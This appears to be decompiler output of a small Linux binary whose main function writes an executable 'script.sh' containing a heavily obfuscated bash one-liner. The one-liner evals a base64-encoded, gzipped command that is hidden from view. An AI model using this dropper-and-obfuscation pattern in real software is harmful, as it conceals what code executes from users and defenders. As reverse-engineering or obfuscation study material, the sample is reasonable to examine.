
// Function: _init

int _init(EVP_PKEY_CTX *ctx)

{
  int iVar1;
  
  iVar1 = 0;
  if (PTR___gmon_start___00103fd0 != (undefined *)0x0) {
    iVar1 = (*(code *)PTR___gmon_start___00103fd0)();
  }
  return iVar1;
}


// Function: FUN_00101020

void FUN_00101020(void)

{
  (*(code *)PTR_00103ff8)();
  return;
}


// Function: _start

void processEntry _start(undefined8 param_1,undefined8 param_2)

{
  undefined1 auStack_8 [8];
  
  (*(code *)PTR___libc_start_main_00103fc0)(main,param_2,&stack0x00000008,0,0,param_1,auStack_8);
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}


// Function: deregister_tm_clones

/* WARNING: Removing unreachable block (ram,0x001010d3) */
/* WARNING: Removing unreachable block (ram,0x001010df) */

void deregister_tm_clones(void)

{
  return;
}


// Function: register_tm_clones

/* WARNING: Removing unreachable block (ram,0x00101114) */
/* WARNING: Removing unreachable block (ram,0x00101120) */

void register_tm_clones(void)

{
  return;
}


// Function: __do_global_dtors_aux

void __do_global_dtors_aux(void)

{
  if (completed_0 == '\0') {
    if (PTR___cxa_finalize_00103fe0 != (undefined *)0x0) {
      __cxa_finalize(__dso_handle);
    }
    deregister_tm_clones();
    completed_0 = 1;
    return;
  }
  return;
}


// Function: main

undefined8 main(void)

{
  int __fd;
  undefined8 uVar1;
  size_t __n;
  ssize_t sVar2;
  
  __fd = open("script.sh",0x241,0x1ed);
  if (__fd < 0) {
    perror("open");
    uVar1 = 1;
  }
  else {
    __n = strlen(
                "#!/bin/bash\n   ${*,} ${@//nj2p#@$\\!/^Bis\\X}  e\\val   \"$(      ${*#+*=\\`gr4#}  ${*~~}   \'p\'r\\i\"n\"tf \'H4sIAEDAzmkC/0tNzshXUPLJz8/OzEtXSMsvUkhUSMtJTLdXUlBWSHEvyEpxjzKPzAo0THSzzPY18jL0y7Es8XMJNfY19rJ0Tre1BQCGqZA9QQAAAA==\'  ${!*} | ${*%b:d\\)} b\"\"\'a\'\'\'s\"e\"6\"${@^^}\"4  -d   ${*}  |  ${*//\\`FsXY^F} ${*#0ms7JMci}  \\gu${*//.Km\\`1B/vmdvatBX}n$\'\\172\'\'i\'p  -c  ${*,,}      )\"  ${*%TB.h}\n"
                );
    sVar2 = write(__fd,
                  "#!/bin/bash\n   ${*,} ${@//nj2p#@$\\!/^Bis\\X}  e\\val   \"$(      ${*#+*=\\`gr4#}  ${*~~}   \'p\'r\\i\"n\"tf \'H4sIAEDAzmkC/0tNzshXUPLJz8/OzEtXSMsvUkhUSMtJTLdXUlBWSHEvyEpxjzKPzAo0THSzzPY18jL0y7Es8XMJNfY19rJ0Tre1BQCGqZA9QQAAAA==\'  ${!*} | ${*%b:d\\)} b\"\"\'a\'\'\'s\"e\"6\"${@^^}\"4  -d   ${*}  |  ${*//\\`FsXY^F} ${*#0ms7JMci}  \\gu${*//.Km\\`1B/vmdvatBX}n$\'\\172\'\'i\'p  -c  ${*,,}      )\"  ${*%TB.h}\n"
                  ,__n);
    if (sVar2 < 0) {
      perror("write");
      close(__fd);
      uVar1 = 1;
    }
    else {
      close(__fd);
      uVar1 = 0;
    }
  }
  return uVar1;
}


// Function: _fini

void _fini(void)

{
  return;
}

